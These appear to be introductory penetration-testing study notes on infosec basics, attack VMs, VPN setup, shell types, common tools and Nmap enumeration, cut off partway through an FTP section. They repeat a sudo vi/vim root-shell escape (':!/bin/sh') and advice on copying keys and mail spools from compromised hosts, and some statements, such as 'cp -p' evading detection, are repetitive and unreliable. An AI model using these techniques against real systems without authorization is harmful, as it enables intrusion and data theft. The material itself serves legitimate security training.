
# Information Security Fundamentals

Information Security (Infosec) is the practice of protecting both physical and electronic data from unauthorized access, alteration, disruption, or unlawful use. The core tenet of this field is maintaining **Information Assurance** through the **CIA Triad**: protecting the Confidentiality, Integrity, and Availability of data. For example, from an offensive perspective, if you need to copy sensitive data (like an SSH key) while maintaining its strict integrity and original timestamps to evade detection, using commands like `cp -p` is essential.

The infosec landscape spans numerous specializations, including:

- Network and Infrastructure Security
    
- Application Security
    
- Security Testing (Penetration Testing)
    
- Systems Auditing
    
- Business Continuity Planning
    
- Digital Forensics
    
- Incident Detection and Response
    

## The Risk Management Process

Data protection must be implemented efficiently without crippling an organization's productivity. To achieve this balance, organizations rely on the Risk Management Process to evaluate and mitigate threats.

|**Step**|**Action**|**Description**|
|---|---|---|
|**1**|**Identify the Risk**|Identify the legal, environmental, market, regulatory, and physical/digital risks the business is exposed to.|
|**2**|**Analyze the Risk**|Determine the potential impact and probability of the risk occurring. Map these risks to existing business procedures and policies.|
|**3**|**Evaluate the Risk**|Rank and prioritize the risks. The organization must decide to **Accept** (unavoidable), **Avoid** (change plans), **Control** (mitigate), or **Transfer** (insure) the risk.|
|**4**|**Deal with Risk**|Interface directly with system stakeholders to eliminate or contain the risks as effectively as possible.|
|**5**|**Monitor Risk**|Constantly monitor the environment for situational changes that could elevate a risk's impact score (e.g., from Low to High).|

## Red Team vs. Blue Team

Infosec is broadly categorized into offensive and defensive disciplines.

- **The Red Team (Offensive):** Emulates real-world adversaries to break into an organization's network, identifying weaknesses before malicious threat actors can exploit them. Core tasks include penetration testing and social engineering. When Red Teamers operate on legacy or stripped-down infrastructure where modern conveniences like `vim` are missing, they must rely heavily on ubiquitous, bare-bones tools like the original `vi` editor.
    
- **The Blue Team (Defensive):** Represents the vast majority of infosec roles. They are responsible for strengthening defenses, analyzing risks, writing policies, responding to active incidents, and deploying security tools to thwart Red Team (or actual adversary) activities.
    

## The Role of the Penetration Tester

A penetration tester (or security assessor) acts as a bridge between the Red and Blue teams. Their role is to identify risks in external and internal networks, including severe misconfigurations or sensitive data exposures.

Assessments range widely based on client needs:

- **White-Box Testing:** Comprehensive testing against all in-scope systems with full architectural knowledge to identify as many vulnerabilities as possible.
    
- **Targeted Red Team Assessments:** Scenario-based emulations focused on achieving a specific objective (e.g., stealing a specific database).
    
- **Social Engineering:** Phishing or vishing campaigns assessing employee security awareness.
    

A highly effective penetration tester understands the broader risk management picture to accurately evaluate and rate the vulnerabilities they discover. For example, testers frequently look for sensitive data exposures by reading local user emails in `/var/mail/`, which often inadvertently reveal cron job execution errors, hidden paths, or hardcoded credentials. Furthermore, testers actively hunt for severe administrative misconfigurations, such as users being granted `sudo` execution rights for `vi` or `vim`, which allows the tester to trivially spawn a root shell by typing `:!/bin/sh` from within the editor.

The ultimate value of a penetration tester lies not just in finding these flaws, but in providing the client with clear reproduction steps and actionable remediation guidance to lower their overall organizational risk.

# Pentest Distributions & Attack Infrastructure

A penetration tester must be capable of deploying, configuring, and maintaining attack platforms across diverse environments. Depending on assessment scope, rules of engagement, and infrastructure design, testing can originate from:

- **Local Virtual Machines (VMs):** Running hypervisors on a dedicated physical host.
    
- **Cloud Instances (VPS):** Externally hosted systems (e.g., AWS EC2, DigitalOcean) used for external perimeter assessments, external password spraying, or redirector infrastructure.
    
- **Client-Hosted Jumpboxes / Workstations:** Internal VMs or physical client-owned workstations placed directly inside the internal network to simulate an insider threat or an assumed-breach scenario.
    

## The "Fresh VM" Mandate & Operational Security

A core operational requirement across professional penetration testing is deploying a **fresh, isolated virtual machine for every assessment**.

- **Cross-Contamination Prevention:** Reusing an attack VM across multiple engagements risks accidentally leaking sensitive client data (e.g., cached NTLM hashes, internal IP lists, proprietary code, or screenshots) into the report deliverables of a different client.
    
- **Data Retention Compliance:** Frameworks such as GDPR, HIPAA, and PCI-DSS mandate strict control over client data lifecycle. Wiping or destroying the VM post-engagement ensures no client-sensitive data or PII—such as credentials extracted from `/var/mail/` spools—remains indefinitely on tester hardware.
    
- **Reproducibility & Automation:** Testers should maintain scripted configuration playbooks (e.g., Bash deployment scripts or Ansible playbooks) to rapidly provision a standardized attack environment with their preferred tools, scripts, and wordlists on top of a fresh base image.
    

## Virtualization Architecture & Hypervisors

Installing a penetration testing distribution directly on bare metal as the primary daily-driver operating system is discouraged. It exposes production files to engagement traffic and makes environment rebuilds tedious. Virtualization provides resource flexibility, rapid snapshot capabilities, and strict network segmentation.

|**Virtualization Tier**|**Technology Examples**|**Implementation Context**|
|---|---|---|
|**Type-1 (Bare-Metal)**|Proxmox VE, VMware ESXi|Installed directly on server hardware. Ideal for permanent home lab environments, building complex Active Directory ranges, and hosting persistent redirectors/listeners.|
|**Type-2 (Hosted)**|VMware Workstation Pro / Player, VirtualBox, Hyper-V|Runs on top of a host OS (Windows/macOS/Linux). Standard configuration for portable attack boxes running on testing laptops.|

### Hypervisor Security Boundaries

Virtual machines create a software-isolated boundary between the host's physical network and the target environment:

- **Traffic Containment:** When interacting with live malware, vulnerable target boxes (e.g., Hack The Box), or client environments, isolation prevents rogue network broadcasts or malicious packets from impacting the host OS.
    
- **Snapshot Resilience:** Before firing high-risk exploits, installing unverified third-party utilities, or making drastic network configuration changes, hypervisor snapshots allow instant rollback to a known-good state.
    
- **VM Breakout Risks:** While virtualization offers strong containment, VM breakout vulnerabilities occasionally surface. Attack environments should still be segregated logically at the network layer.
    

### Deployment Formats: ISO vs. OVA

When provisioning a Linux attack VM, distributions are typically acquired in one of two formats:

```
                      ┌───────────────────────────┐
                      │    Deployment Formats     │
                      └─────────────┬─────────────┘
                                    │
            ┌───────────────────────┴───────────────────────┐
            ▼                                               ▼
┌───────────────────────┐                       ┌───────────────────────┐
│       ISO Image       │                       │     OVA Appliance     │
├───────────────────────┤                       ├───────────────────────┤
│ • Raw CD/DVD installer│                       │ • Pre-configured VM   │
│ • Custom partitioning │                       │ • Open Virtualization │
│ • Full-disk encryption│                       │   Format (XML) + VMDK │
│ • Granular package    │                       │ • Near-instant import │
│   selection           │                       │ • Standardized defaults│
└───────────────────────┘                       └───────────────────────┘
```

## 1. Optical Disc Image (ISO)

- **Structure:** A raw disc image containing the installation media and bootloader.
    
- **Operational Trade-off:** Requires a manual installation process, taking more time to deploy.
    
- **Advantages:** Complete architectural control. Allows setup of Full-Disk Encryption (LUKS)—essential for protecting client data at rest—along with custom partition tables, desktop environment selection (e.g., MATE, XFCE), and tailored locale settings.
    

### 2. Open Virtual Appliance (OVA)

- **Structure:** An archive package containing an OVF (Open Virtualization Format) XML descriptor file specifying virtual hardware requirements (CPU, RAM, network adapters) paired with a VMDK (Virtual Machine Disk) file containing the installed OS.
    
- **Operational Trade-off:** Default credentials, partitioning schemes, and disk sizes are predetermined by the creator.
    
- **Advantages:** Rapid, turn-key deployment. Can be imported directly into VMware or VirtualBox within minutes, making it ideal for spinning up clean, disposable machines under tight engagement deadlines.
    

## Distro Ecosystem: Parrot Security OS & Pwnbox

While specialized distributions like Kali Linux and Parrot Security OS come preloaded with hundreds of offensive security utilities, real-world engagements require maintaining a curated list of tools rather than relying on bloatware.

Parrot Security OS serves as the default underlying distribution for HTB's in-browser **Pwnbox**:

- **Core Architecture:** Built on top of Debian Stable/Testing, utilizing the MATE desktop environment for minimal resource consumption.
    
- **Pwnbox Integration:** The browser-based Pwnbox provides instant access to targets routed through internal platform networks without local hypervisor overhead.
    
- **Target Routing Dynamics:**
    
    - _Docker Instances:_ Directly exposed and routable through internal platform ports without requiring a separate network tunnel.
        
    - _Full Lab / Active Directory Targets:_ Require VPN encapsulation. When testing from a local attack VM instead of Pwnbox, connection requires downloading an OpenVPN profile (`.ovpn`) to route traffic through a dedicated `tun0` interface.
        

## Attack Box Staging & Target Interactivity

When building out your attack VM, operational readiness requires preparing for systems that lack modern administration luxuries:

- **Editor Fluency:** While modern attack boxes come equipped with feature-packed tools like `vim` or GUI-based IDEs, target machines, IoT devices, or stripped-down containers frequently offer only the original, bare-bones `vi` binary. Knowing how to operate within raw `vi` ensures you can adjust reverse shells, Python payloads, and local scripts directly on target systems.
    
- **Privilege Awareness:** As noted during host auditing, if a target system administrator grants a low-privileged user `sudo` rights on text editors like `vi` or `vim`, this misconfiguration can be exploited by typing `:!/bin/sh` from within the editor to spawn a root shell.
    
- **Staging Toolsets & Data Integrity:** Attack VMs should maintain local staging directories (e.g., `/opt/tools/`) housing standalone binaries (Chisel, Mimikatz, LinPEAS, static Nmap builds). When downloading scripts or exfiltrating proof artifacts, utilizing commands that preserve metadata, such as `cp -p`, ensures timestamps and permissions remain untampered for accurate evidentiary tracking.

# Penetration Testing: Organization & Documentation

Whether executing a client assessment, tackling a CTF, or moving through lab environments, meticulous organization is a non-negotiable skill. A highly technical but disorganized penetration tester will struggle to produce actionable reports or backtrack their steps during an engagement. Establishing a rigid documentation methodology ensures efficiency, accuracy, and operational security.

## 1. Standardized Directory Structure

Every assessment—whether an Internal Penetration Test (IPT) or an External Penetration Test (EPT)—requires a dedicated, isolated folder structure on your attack machine. This prevents cross-contamination of client data and keeps assets rapidly accessible.

Plaintext

```
Projects/
└── Acme Company
    ├── EPT
    │   ├── evidence
    │   │   ├── credentials
    │   │   ├── data
    │   │   └── screenshots
    │   ├── logs
    │   ├── scans
    │   ├── scope
    │   └── tools
    └── IPT
        ├── evidence
        │   ├── credentials
        │   ├── data
        │   └── screenshots
        ├── logs
        ├── scans
        ├── scope
        └── tools
```

**Directory Breakdown & Evidence Handling:**

- **`scope/`:** Stores the scoping documents, target IP lists, and CIDR ranges.
    
- **`scans/` & `logs/`:** Houses raw tool outputs (e.g., Nmap XML files, Burp Suite state files, and active terminal logging).
    
- **`tools/`:** Contains engagement-specific scripts or modified PoCs.
    
- **`evidence/`:** The repository for exfiltrated databases, screenshots, and credentials.
    
    - _Operational Security Note:_ When copying sensitive artifacts (such as SSH keys or local mail spools) from a compromised host into your local evidence folder, always use the `cp -p` command to preserve the exact original permissions and timestamps. If you need to exfiltrate an entire directory of juicy data, utilize the `cp -r` flag for recursive copying.
        

## 2. Note-Taking Tools & Cloud Security

Selecting the right note-taking application is highly personal, but mastering **Markdown** is universally recommended for formatting structured, visually appealing technical notes.

Common tools include:

- Obsidian (Markdown-native)
    
- Cherrytree (Hierarchical, local)
    
- Visual Studio Code
    
- Notion / GitBook (Wiki-style)
    
- Evernote / Sublime Text / Notepad++
    

> **Critical Security Warning:** You must ensure that live client data is **only stored locally** and never synced to public cloud servers. During the enumeration phase, you will frequently uncover highly sensitive information—such as password reset tokens, hardcoded backup credentials, or cron job execution errors—by reading local user emails within the `/var/mail/` directory. Placing this unencrypted, sensitive data into a cloud-synced platform like Notion or Evernote constitutes a severe breach of client confidentiality.

## 3. Maintaining a Knowledge Base & Checklists

Every information security professional must cultivate a personal knowledge base. Relying solely on memory during a time-boxed engagement is a recipe for failure.

**Cheat Sheets & Quick References:** Aggregate every successful payload, one-liner, and system quirk into accessible cheat sheets. For example, your reference guide should explicitly document environmental limitations: while modern Linux distributions default to the feature-rich `vim` editor (which offers syntax highlighting and multi-level undo), stripped-down IoT devices or restricted containers will often only have the ancient, bare-bones `vi` installed. You must know how to survive in `vi` to fix broken Python exploit scripts on the fly.

**Methodology Checklists:** Maintain step-by-step checklists for each phase of an assessment (e.g., Active Directory Enumeration, Web Application Testing, Linux Privilege Escalation).

- _Example Checklist Entry:_ Always check `sudo -l` for text editors. If a system administrator allows a low-privileged user to execute `vi` or `vim` via `sudo`, you can instantly spawn a root shell by entering `:!/bin/sh` from within the editor.
    

## 4. The Vulnerability Database

To streamline the final reporting phase, build a standardized vulnerability database (e.g., via a spreadsheet or a custom wiki tool). Pre-writing the bulk of your findings saves countless hours of rework.

A robust database entry should template the following fields:

- **Finding Title** (e.g., _Anonymous FTP Access_)
    
- **Description** (The technical nature of the flaw)
    
- **Impact** (The business risk if exploited)
    
- **Remediation Advice** (Actionable steps to fix the root cause)
    
- **References** (Links to CVEs, OWASP, or vendor patches)
    

By having these descriptions drafted in advance, you only need to customize the reproduction steps and target IPs to fit the specific client environment, allowing you to deliver a polished, high-quality report rapidly.

# Virtual Private Networks (VPN) in Penetration Testing

A Virtual Private Network (VPN) creates an encrypted tunnel across untrusted or public networks, allowing an external client to route traffic into a private network infrastructure. Once the tunnel is established, the remote device functions logically as if it were physically cabled into the target subnet, receiving a local IP address assigned by the VPN concentrator.

## 1. Remote Access Architectures

Remote access VPNs broadly fall into two architectural categories based on where encapsulation occurs:

| **Architecture**                       | **Mechanism**                                                                                 | **Deployment Characteristics**                                                                                                                                          | **Use Cases**                                                                       |
| -------------------------------------- | --------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------- |
| **SSL/TLS Clientless VPN**             | Operates primarily at Layer 7 through the web browser.                                        | No dedicated client software required on the endpoint; authentication is handled via a secure web portal.                                                               | Accessing web portals, internal wikis, or browser-based intranet dashboards.        |
| **Client-Based VPN (IPsec / OpenVPN)** | Operates at Layer 3 (Network Layer) or Layer 2 (Data Link Layer) using local client software. | Requires a local daemon (e.g., `openvpn`, `wireguard`, Cisco AnyConnect) to manage virtual interfaces (`tun`/`tap`). Encapsulates and routes all designated IP traffic. | Full-scope penetration tests, internal infrastructure auditing, and CTF/lab access. |

### Routing Behaviors: Split Tunneling vs. Full Tunneling

- **Full Tunnel:** All outbound traffic (including routine public internet browsing) is encapsulated and forwarded through the VPN gateway. The client's public identity is completely masked behind the VPN egress node.
    
- **Split Tunnel:** Only traffic destined for specific target subnets (e.g., `10.129.0.0/16`) traverses the encrypted tunnel. General internet browsing continues through the client's local physical gateway (`eth0` or `wlan0`), preserving bandwidth and preventing unnecessary latency.
    

## 2. Threat Modeling: Lab Environments as Hostile Networks

When connecting to platforms like Hack The Box (HTB) or client testing ranges, **the VPN subnet must always be treated as a hostile network**. The virtual subnet is shared with other security researchers, compromised endpoints, and purposefully vulnerable machines that may harbor automated exploit worms or active threat actors.

**Operational Security Requirements for the Attack Box:**

- **Host Isolation:** Never connect your primary host OS directly to an untrusted lab VPN. Always originate the connection from within an isolated virtual machine.
    
- **Dedicated Workspaces:** Maintain strict separation between platforms. Never use the same attack VM for commercial client engagements and practice lab platforms (HTB/CTFs) to prevent credential contamination, IP leakage, or cross-environment artifact pollution.
    
- **Local Listener Hardening:**
    
    - Bind local web servers (e.g., Python `http.server`) and payload listeners (e.g., `nc -lvnp`) explicitly to the tunnel interface IP address rather than `0.0.0.0`. Binding to `0.0.0.0` exposes staging tools and incoming connections to all other nodes on the VPN.
        
    - Ensure any host-level SSH daemon is locked down: disable password authentication in `/etc/ssh/sshd_config`, enforce public-key authentication, and disallow root logins.
        
- **Data Integrity & Staging:** When staging tools, pulling down proof artifacts, or copying scripts inside the lab environment, preserve target metadata and permission boundaries using `cp -p`.
    

## 3. OpenVPN Execution & Connection Lifecycle

HTB and many corporate assessment gateways supply configuration files with the `.ovpn` extension. These are unified configuration files containing the remote server endpoints, protocol settings (typically UDP port 1194 or TCP port 443), cryptographic settings, and embedded cryptographic materials (`<ca>`, `<cert>`, `<key>`, and `<tls-auth>`).

### Establishing the Tunnel

The OpenVPN daemon requires administrative privileges to instantiate virtual network devices and manipulate the kernel's routing table:

Bash

```
sudo openvpn user.ovpn
```

**Key Phases in Connection Output:**

- **Control Channel Authentication:** Performs cryptographic HMAC verification (e.g., SHA-256) to authenticate the initial TLS handshake and protect against replay attacks or unauthorized port probing.
    
- **TLS Handshake & Cipher Negotiation:** Authenticates the endpoints and negotiates symmetric encryption keys (e.g., AES-256-GCM) for data channel traffic.
    
- **Tunnel Device Configuration:** Instantiates the virtual interface (typically `tun0`), assigns the designated internal IP, and sets the Maximum Transmission Unit (MTU, typically 1500).
    
- **`Initialization Sequence Completed`:** Confirms the handshake succeeded, interface bindings are operational, and routing table modifications have executed.
    

## 4. Network Inspection & Routing Verification

After launching the VPN in the background or a dedicated terminal, verify interface binding and kernel routing using standard network management utilities.

### Inspecting the Tunnel Interface (`tun0`)

``` bash
ip addr show tun0
```

_Alternative legacy command:_

``` bash
ifconfig tun0
```

```
tun0: flags=4305<UP,POINTOPOINT,RUNNING,NOARP,MULTICAST>  mtu 1500
        inet 10.10.14.5  netmask 255.255.254.0  destination 10.10.14.5
        inet6 fe80::d82f:301a:a94a:8723  prefixlen 64  scopeid 0x20<link>
```

- **`POINTOPOINT`**: Indicates a Layer 3 (TUN) tunnel where packets are routed purely at the IP layer without Layer 2 Ethernet MAC framing.
    
- **`inet 10.10.14.5`**: Your dynamic assigned IP address within the testing subnet. This IP must be supplied as the callback host (`LHOST`) for all reverse shells and payload delivery mechanisms.
    

### Verifying the Routing Table

Verify that the target network traffic is directed through the tunnel rather than defaulting to your local ISP gateway:

```bash
ip route show
```

_Alternative legacy command:_

``` bash
netstat -rn
```

```
Kernel IP routing table
Destination     Gateway         Genmask         Flags   MSS Window  irtt Iface
0.0.0.0         192.168.1.1     0.0.0.0         UG        0 0          0 eth0
10.10.14.0      0.0.0.0         255.255.254.0   U         0 0          0 tun0
10.129.0.0      10.10.14.1      255.255.0.0     UG        0 0          0 tun0
192.168.1.0     0.0.0.0         255.255.255.0   U         0 0          0 eth0
```

**Route Analysis:**

- `0.0.0.0 via 192.168.1.1 dev eth0`: The default gateway. All normal internet traffic exits via your local physical gateway.
    
- `10.10.14.0/23 dev tun0`: The directly connected VPN subnet where local testing peers and gateways reside.
    
- `10.129.0.0/16 via 10.10.14.1 dev tun0`: The target network route. Any traffic targeted toward the `10.129.0.0/16` range (such as HTB target boxes) is explicitly directed through the `tun0` interface via the VPN gateway (`10.10.14.1`).
    

## 5. Troubleshooting Common VPN Issues

- **Subnet Collision:** If your local physical LAN (e.g., home router assigning `10.10.14.0/24`) overlaps with the VPN pool, routing conflicts occur. Modify the local DHCP scope on the physical router to standard ranges like `192.168.1.0/24` or `172.16.0.0/24`.
    
- **MTU Packet Fragmentation:** In certain network configurations, large packets traversing the tunnel exceed the maximum payload size, causing TCP packets to drop or scans to hang. If experiencing unusual disconnects or truncated web responses, append `--mssfix 1400` to the OpenVPN invocation to force smaller TCP segment sizes.
    
- **DNS Leaks / Resolv Overwrites:** Connecting to a client or lab VPN can alter `/etc/resolv.conf`. Ensure internal testing domain resolution works properly without leaking corporate lookups to your local ISP DNS.


# Common Infosec Technologies & Terminology

The information security landscape is built upon foundational technologies and networking concepts. A firm grasp of these core components is essential before diving into vulnerability assessment and exploitation.

## 1. Shells & Command Interfaces

A **shell** is a program that takes input from the user via the keyboard and passes it to the operating system to execute specific functions. Most Linux systems use **Bash** (Bourne Again Shell) as the default, though others like `sh`, `zsh`, and `fish` are common.

When penetration testers talk about "getting a shell," they mean they have successfully exploited a target and obtained command-line access. There are three primary types of shells used in offensive security:

|**Shell Type**|**Description**|
|---|---|
|**Reverse Shell**|The target initiates a connection _back_ to a listener running on your attack machine. This is typically used to bypass inbound firewall rules.|
|**Bind Shell**|The payload opens a specific port on the target host and waits (binds) for your attack machine to connect to it.|
|**Web Shell**|A script (e.g., PHP, ASPX) uploaded to a compromised web server that allows you to execute OS commands via a web browser.|

**Operating in Restricted Shells:** When you catch a reverse shell on a legacy system, an embedded IoT device, or a stripped-down Docker container, modern text editors like `vim` or `nano` are frequently missing. You must be comfortable operating the ubiquitous, bare-bones `vi` editor to modify files or fix Python scripts directly from your shell. Furthermore, if you are enumerating a host and find a misconfiguration where an administrator allows your user to run `vi` or `vim` via `sudo`, you can instantly spawn a root shell by executing the following command from within the editor:
``` bash
:!/bin/sh
```

## 2. Network Ports & Protocols

Ports are virtual endpoints managed by the operating system that allow computers to differentiate between various types of network traffic. There are 65,535 TCP ports and 65,535 UDP ports.

- **TCP (Transmission Control Protocol):** Connection-oriented. Requires a three-way handshake to establish a reliable connection before data is sent.
    
- **UDP (User Datagram Protocol):** Connectionless. Packets are sent without a handshake, prioritizing speed over reliability (often used for time-sensitive or real-time applications).
    

**Common Penetration Testing Ports:**

You must be able to recognize standard service ports instantly to prioritize your enumeration efforts effectively.

|**Port(s)**|**Protocol**|**Service**|
|---|---|---|
|**20 / 21 (TCP)**|FTP|File Transfer Protocol|
|**22 (TCP)**|SSH|Secure Shell|
|**23 (TCP)**|Telnet|Unencrypted text communications|
|**25 (TCP)**|SMTP|Simple Mail Transfer Protocol|
|**80 (TCP)**|HTTP|Unencrypted web traffic|
|**161 (TCP/UDP)**|SNMP|Simple Network Management Protocol|
|**389 (TCP/UDP)**|LDAP|Lightweight Directory Access Protocol|
|**443 (TCP)**|HTTPS|Encrypted web traffic (SSL/TLS)|
|**445 (TCP)**|SMB|Server Message Block (Windows File Sharing)|
|**3389 (TCP)**|RDP|Remote Desktop Protocol|

## 3. Web Servers & Application Security

A web server (running typically on TCP 80 or 443) routes HTTP/HTTPS traffic from client browsers to the appropriate back-end applications. Because web applications are public-facing, they present a massive attack surface.

During an assessment, you may find that some web applications or internal services are configured to send system notifications or log summaries to local users instead of external email addresses. If you compromise a low-privileged account, checking the `/var/mail/` directory can reveal exactly how these web applications interact with the backend operating system, potentially exposing sensitive data.

### The OWASP Top 10 (2021)

The Open Web Application Security Project (OWASP) maintains a standardized list of the most critical web application security risks. This list forms the foundation for most web application penetration testing methodologies.

1. **Broken Access Control:** Failures to properly restrict user permissions, allowing unauthorized access to data or administrative functionality.
    
2. **Cryptographic Failures:** Weak encryption or transmission of plaintext data, leading to sensitive data exposure.
    
3. **Injection:** User-supplied data is not validated or sanitized, allowing attackers to execute malicious commands (e.g., SQL Injection, Command Injection).
    
4. **Insecure Design:** Flaws arising from missing or ineffective security controls integrated during the application's architectural design phase.
    
5. **Security Misconfiguration:** Insecure default settings, open cloud storage, verbose error messages, or missing HTTP security headers.
    
6. **Vulnerable and Outdated Components:** Utilizing unsupported, legacy, or unpatched client/server-side libraries.
    
7. **Identification and Authentication Failures:** Flaws in session management and login mechanisms that allow identity theft or credential brute-forcing.
    
8. **Software and Data Integrity Failures:** Applications relying on untrusted plugins, CI/CD pipelines, or CDNs without verifying their integrity.
    
9. **Security Logging and Monitoring Failures:** Insufficient logging that prevents blue teams from detecting, escalating, and responding to active breaches.
    
10. **Server-Side Request Forgery (SSRF):** The application fetches a remote resource without validating the user-supplied URL, allowing attackers to coerce the server into scanning internal networks or bypassing firewalls.

# Basic Tools
Essential command-line tools like SSH, Netcat, Tmux, and Vim form the operational foundation of penetration testing. While not explicitly designed as offensive weapons, mastering these utilities is critical for navigating target systems, managing connections, and modifying exploits on the fly.

## 1. Secure Shell (SSH)

SSH is a network protocol operating on TCP port 22 that provides secure, encrypted remote access to a system. It utilizes a client-server model and authenticates users via passwords or public/private key pairs.

During an assessment, compromised cleartext credentials or private keys can be used to establish an SSH session. SSH connections are vastly superior to standard reverse shells because they are highly stable, provide a fully interactive terminal, and can be used as a "jump host" to pivot into internal networks using port forwarding.

``` Bash
ssh Bob@10.10.10.10
```

## 2. Netcat & Socat

Netcat (`nc`) is a versatile network utility used to read and write data across TCP and UDP connections. Penetration testers primarily use it to catch reverse shells, transfer files, or perform banner grabbing to identify running services.

``` bash
netcat 10.10.10.10 22
```

**Socat** is a more advanced alternative to Netcat. It supports features that Netcat lacks, such as connecting to serial devices, advanced port forwarding, and the ability to upgrade a basic reverse shell into a fully interactive TTY. Dropping a static Socat binary onto a compromised host is a standard technique for stabilizing access.

## 3. Tmux (Terminal Multiplexer)

Tmux expands a single terminal window into a highly organized workspace, allowing you to run multiple terminal sessions, split them into panes, and detach/reattach without losing your running processes (essential for long-running scans or logging).

``` bash
sudo apt install tmux -y
```

All Tmux commands require a prefix keystroke, which defaults to **`CTRL + B`**.

- **`c`**: Create a new window.
    
- **`0-9`**: Switch to a specific numbered window.
    
- **`SHIFT + %`**: Split the current window vertically.
    
- **`SHIFT + "`**: Split the current window horizontally.
    
- **`Arrow Keys`**: Navigate between active panes.

Tmux cheatsheet: `https://tmuxcheatsheet.com/`

## 4. Vim & Vi

Vim (Vi IMproved) and its predecessor, Vi, are entirely keyboard-driven text editors. Understanding the distinction between the two is vital for operating in diverse target environments.

While `vim` is the modern standard offering syntax highlighting and multi-level undo, the original `vi` is ancient and bare-bones. However, `vi` is ubiquitous and found on almost 100% of Unix/Linux systems. When you obtain a shell on a legacy system, an embedded IoT device, or a highly restricted Docker container, `vim` will likely be missing, forcing you to rely on `vi` to edit configuration files or fix broken exploit scripts.

``` bash
vim /etc/hosts
```

**Core Navigation & Modes:**

- **Normal Mode:** The default mode for navigation and text manipulation.
    
- **Insert Mode:** Enter by pressing `i`. Used for typing text. Exit back to Normal mode by pressing `ESC`.
    
- **Command Mode:** Enter by typing `:` from Normal mode to save or quit.
    

**Essential Shortcuts (Normal Mode):**

| **Command**   | **Action**                                |
| ------------- | ----------------------------------------- |
| `x`           | Cut character                             |
| `dw`          | Cut word                                  |
| `dd`          | Cut full line                             |
| `yw` / `yy`   | Copy word / Copy full line                |
| `p`           | Paste                                     |
| `:w` / **`:q` | Save (write) / Quit                       |
| `:wq` / `:q!` | Save and quit / Force quit without saving |

**Privilege Escalation Risk:** Both `vi` and `vim` are incredibly dangerous if a system administrator allows a low-privileged user to run them with `sudo`. Because both editors allow you to execute system commands from within the editor, you can easily spawn a root shell. Once inside the editor via `sudo`, typing `:!/bin/sh` will immediately spawn a shell with root privileges.

vim cheatsheet: `https://vimsheet.com/`

# Service Scanning & Network Enumeration

Service scanning transitions an assessment from passive reconnaissance into active network engagement. The objective is to identify running services, map network attack surfaces, determine exact software versions, and uncover misconfigurations or known vulnerabilities that can be leveraged for unauthorized access or remote code execution.

## 1. Networking Fundamentals: Ports & Services

A **service** is an application running on a host that listens for incoming network connections to perform tasks for clients or other computers. A computer hosting these services is designated as a server.

- **Port Allocations:** Network interfaces utilize 16-bit port numbers ranging from `0` to `65,535`.
    
    - **Port 0:** Reserved in TCP/UDP networking. It is treated as a wildcard port; if a service attempts to bind to port 0, the operating system dynamically rebinds it to the next available ephemeral port above `1024`.
        
    - **Well-Known Ports (`1` to `1,023`):** Reserved for privileged system services (e.g., HTTP, SSH, FTP, SMB). Binding to these ports on Unix/Linux systems requires root privileges.
        
    - **Registered / Dynamic Ports (`1,024` to `65,535`):** Used for user applications, non-privileged services, and ephemeral outbound client connections.
        
- **Operating System Heuristics:** Open ports provide immediate indicators of the target's operating system:
    
    - Port `3389/TCP` (RDP) or Port `445/TCP` (SMB without Samba flags) strongly indicates a **Windows** target.
        
    - Port `22/TCP` (SSH) typically points to **Linux/Unix**, though modern Windows servers can optionally run OpenSSH.
        

## 2. Network Mapping with Nmap

Nmap (Network Mapper) automates port discovery, service detection, operating system fingerprinting, and scriptable vulnerability scanning.

### Port States

Nmap categorizes scanned ports into distinct states based on packet responses:

- **`open`:** An application is actively accepting connections (e.g., received a `SYN/ACK` packet in TCP).
    
- **`closed`:** The port is accessible (received an `RST` packet), but no application is listening.
    
- **`filtered`:** Nmap cannot determine if the port is open because network filters, firewalls, or router ACLs block probes or drop response packets without reply.
    

### Default Scan vs. Comprehensive Scan

A default Nmap invocation scans only the **top 1,000 most common ports**:


``` bash
nmap 10.129.42.253
```

```
PORT    STATE SERVICE
21/tcp  open  ftp
22/tcp  open  ssh
80/tcp  open  http
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds
```

To prevent missing non-standard services (e.g., web servers on port `8080` or alternative SSH on `2222`), execute a comprehensive scan targeting all 65,535 ports, combining service version detection (`-sV`) and default scripts (`-sC`):

``` bash
nmap -sV -sC -p- 10.129.42.253
```

- **`-sV` (Version Detection):** Interrogates open ports using probes from a database of over 1,000 service signatures to identify application names and exact build numbers.
    
- **`-sC` (Default Script Engine):** Runs a curated suite of lightweight, non-intrusive Lua scripts (NSE) to gather banners, identify software titles, and check for standard configurations.
    
- **`-p-`:** Scans the full range from port `1` through `65,535`.
    

## 3. Advanced Fingerprinting Techniques

### Operating System Fingerprinting via Package Changelogs

When Nmap runs `-sV` against service daemons like OpenSSH, the service banner often leaks internal distribution backport numbers:

```
22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.1 (Ubuntu Linux; protocol 2.0)
```

Linux distributions package software with distinct release suffixes. The banner `OpenSSH 8.2p1 Ubuntu 4ubuntu0.1` corresponds to the Debian/Ubuntu package naming convention `1:8.2p1-4ubuntu0.1`.

Cross-referencing this package release with official distribution changelogs identifies that this exact build belongs to **Ubuntu 20.04 LTS (Focal Fossa)**, originally released on April 23, 2020.

> **Methodology Note:** Cross-referencing package banners provides high-accuracy OS mapping, but must be corroborated with other indicators; system administrators can manually compile newer software packages on older, unpatched distributions.

### Web Enumeration via NSE Scripts

Default scripts automatically capture server headers and HTML metadata:

```
80/tcp open http Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: PHP 7.4.3 - phpinfo()
```

The presence of a `phpinfo()` title flags an active configuration file (`index.php`), exposing PHP versions, environment variables, loaded modules, and internal server paths.

### Custom Nmap Script Execution

For targeted audits, specific NSE scripts can be invoked directly:

``` bash
# Locate available NSE scripts for a specific software
locate scripts/citrix

# Execute a targeted script against a specific port
nmap --script citrix-enum-apps -p 443 10.129.42.253
```

## 4. Protocol Enumeration & Exploitation Vectors

## Banner Grabbing

Banner grabbing initiates a raw connection to inspect the unprompted greeting string returned by a service daemon.

Using Netcat:

```bash
nc -nv 10.129.42.253 21
```

Using Nmap Script Engine across an entire subnet:

```bash
nmap -sV --script=banner -p 21 10.10.10.0/24
```

### FTP (File Transfer Protocol - Port 21)

FTP transfers unencrypted files across the network. A common critical misconfiguration is allowing unauthenticated or anonymous access.

**Nmap Scan Output:**

```
21/tcp open ftp vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
